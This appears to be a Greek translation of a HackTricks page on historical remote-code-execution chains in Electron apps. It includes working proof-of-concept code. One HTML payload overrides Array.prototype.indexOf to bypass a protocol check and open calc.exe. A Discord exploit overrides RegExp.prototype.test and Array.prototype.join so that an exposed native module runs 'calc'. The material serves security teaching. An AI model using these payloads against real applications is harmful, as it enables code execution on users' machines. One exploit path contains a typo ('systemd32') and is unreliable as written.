# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>RCE στο Electron μέσω κώδικα preload και contextIsolation

{{#include ../../banners/hacktricks-training.md}}

Πρόκειται για **ιστορικές αλυσίδες επιθέσεων** στις οποίες ο κώδικας preload μοιραζόταν ενσωματωμένα στοιχεία της JavaScript ή προνομιούχα API με περιεχόμενο renderer που ελεγχόταν από εισβολέα. Όταν είναι ενεργοποιημένη η απομόνωση περιβάλλοντος (context isolation), το preload και η σελίδα έχουν κανονικά ξεχωριστά περιβάλλοντα εκτέλεσης JavaScript, επομένως οι παρακάμψεις πρωτοτύπων στη σελίδα δεν επηρεάζουν αυτόματα τα αντικείμενα του preload. Επαληθεύστε την αλυσίδα με βάση την ακριβή έκδοση του Electron/της εφαρμογής και την υλοποίηση της γέφυρας.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>Παράδειγμα 1

Παράδειγμα από [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>

Αυτός ο κώδικας ανοίγει συνδέσμους http(s) με το προεπιλεγμένο πρόγραμμα περιήγησης:

![RCE στο Electron μέσω κώδικα preload και contextIsolation - Παράδειγμα 1: Αυτός ο κώδικας ανοίγει συνδέσμους http(s) με το προεπιλεγμένο πρόγραμμα περιήγησης](<../../images/image (768).png>)

Στην ιστορική εφαρμογή που επηρεαζόταν, μια μετάβαση σε τοπικό αρχείο, όπως η `file:///C:/Windows/System32/calc.exe`, μπορούσε να οδηγήσει σε διαδρομή εκκίνησης του λειτουργικού συστήματος· η `SAFE_PROTOCOLS.indexOf` προοριζόταν να το αποτρέψει.

Επομένως, ένας εισβολέας μπορούσε να εισαγάγει αυτόν τον κώδικα JS μέσω XSS ή αυθαίρετης μετάβασης σε σελίδα:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

Καθώς η κλήση της `SAFE_PROTOCOLS.indexOf` επιστρέφει πάντα 1337, ο εισβολέας μπορεί να παρακάμψει την προστασία και να εκτελέσει την αριθμομηχανή. Τελικό exploit:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Ελέγξτε τις αρχικές διαφάνειες για άλλους τρόπους εκτέλεσης προγραμμάτων χωρίς να εμφανίζεται αίτημα άδειας.<sup>[[1]](#references)</sup>

Η ιστορική αλυσίδα επίθεσης του Discord εξέταζε επίσης τη φόρτωση από διαδρομή τύπου UNC `file://127.0.0.1/electron/rce.jar` ως άλλη πιθανή διαδρομή εκτέλεσης· επαληθεύστε αν είναι προσβάσιμη στην ακριβή έκδοση των Windows/Electron.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Παράδειγμα 2: RCE στην εφαρμογή Discord

Παράδειγμα από [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>

Κατά τον έλεγχο των σεναρίων preload, διαπίστωσα ότι το Discord εκθέτει τη συνάρτηση, η οποία επιτρέπει την κλήση ορισμένων επιτρεπόμενων λειτουργικών μονάδων μέσω του `DiscordNative.nativeModules.requireModule('MODULE-NAME')`, στη σελίδα ιστού.\
Εδώ δεν μπορούσα να χρησιμοποιήσω απευθείας λειτουργικές μονάδες που μπορούν να χρησιμοποιηθούν για RCE, όπως τη λειτουργική μονάδα _child_process_ , αλλά **εντόπισα κώδικα που επιτρέπει την επίτευξη RCE μέσω παράκαμψης των ενσωματωμένων μεθόδων της JavaScript** και παρέμβασης στην εκτέλεση της εκτεθειμένης λειτουργικής μονάδας.

Ακολουθεί το PoC. Μπόρεσα να επιβεβαιώσω ότι η εφαρμογή **calc** **εμφανίζεται** όταν κ**αλώ τη συνάρτηση `getGPUDriverVersions`** , η οποία ορίζεται στη λειτουργική μονάδα «_discord_utils_» από τα devTools, ενώ **παρακάμπτω τις `RegExp.prototype.test` και `Array.prototype.join`**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

Η συνάρτηση `getGPUDriverVersions` επιχειρεί να εκτελέσει το πρόγραμμα χρησιμοποιώντας τη βιβλιοθήκη «_execa_», ως εξής:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

Συνήθως η _execa_ προσπαθεί να εκτελέσει το «_nvidia-smi.exe_», που καθορίζεται στη μεταβλητή `nvidiaSmiPath`, ωστόσο, λόγω των παρακαμπτόμενων `RegExp.prototype.test` και `Array.prototype.join`, **το όρισμα αντικαθίσταται με «**_**calc**_**» κατά την _execa**_**εσωτερική επεξεργασία**.

Συγκεκριμένα, το όρισμα αντικαθίσταται μέσω επιρροής στις διαδρομές επίλυσης εντολών και επεξεργασίας ορισμάτων του ιστορικού αναλυτή `cross-spawn`.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Electron: Εκμετάλλευση της έλλειψης απομόνωσης περιβάλλοντος - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [Απομακρυσμένη εκτέλεση κώδικα (RCE) στην εφαρμογή Discord Desktop](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — Απομόνωση περιβάλλοντος](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [Αναθεώρηση του parser του `node-cross-spawn` και ακριβείς διαδρομές που χρησιμοποιούνται στην αλυσίδα (γραμμές 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
